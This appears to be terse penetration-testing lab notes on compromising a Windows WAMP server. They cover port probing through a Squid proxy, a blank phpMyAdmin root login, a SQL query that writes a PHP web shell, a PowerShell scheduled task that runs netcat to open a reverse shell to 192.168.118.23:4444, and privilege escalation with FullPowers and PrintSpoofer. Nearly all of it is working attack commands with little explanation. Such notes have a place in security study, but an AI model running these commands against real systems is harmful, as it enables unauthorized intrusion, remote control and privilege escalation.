#To scan itself on port 80  
curl -i --proxy http://$IP:3128 http://$IP  
  
#To scan itself on port 443  
curl -i --proxy http://$IP:3128 http://$IP:443  
  
#To scan itself on port 8000  
curl -i --proxy http://$IP:3128 http://$IP:8000

use burp to setup proxy on squid port

phpadmin access root:blank

```
SELECT '<?php system($_GET["cmd"]); ?>' INTO OUTFILE 'C:/wamp/www/shell.php';
```

http://192.168.244.189:8080/shell.php?cmd=whoami

https://github.com/itm4n/FullPowers

```
# Create a list of privileges
PS C:\Windows\system32> [System.String[]]$Privs = "SeAssignPrimaryTokenPrivilege", "SeAuditPrivilege", "SeChangeNotifyPrivilege", "SeCreateGlobalPrivilege", "SeImpersonatePrivilege", "SeIncreaseWorkingSetPrivilege"

# Create a Principal for the task 
PS C:\Windows\system32> $TaskPrincipal = New-ScheduledTaskPrincipal -UserId "LOCALSERVICE" -LogonType ServiceAccount -RequiredPrivilege $Privs

# Create an action for the task 
PS C:\Windows\system32> $TaskAction = New-ScheduledTaskAction -Execute "powershell.exe" -Argument "-Exec Bypass -Command `"C:\wamp\www\nc.exe 192.168.118.23 4444 -e cmd.exe`""

# Create the task
PS C:\Windows\system32> Register-ScheduledTask -Action $TaskAction -TaskName "GrantAllPerms" -Principal $TaskPrincipal

TaskPath                                       TaskName                          State     
--------                                       --------                          -----     
\                                              GrantAllPerms                     Ready     

# Start the task
PS C:\Windows\system32> Start-ScheduledTask -TaskName "GrantAllPerms"
```

PrintSpoofer.exe -i -c "cmd /c cmd.exe"
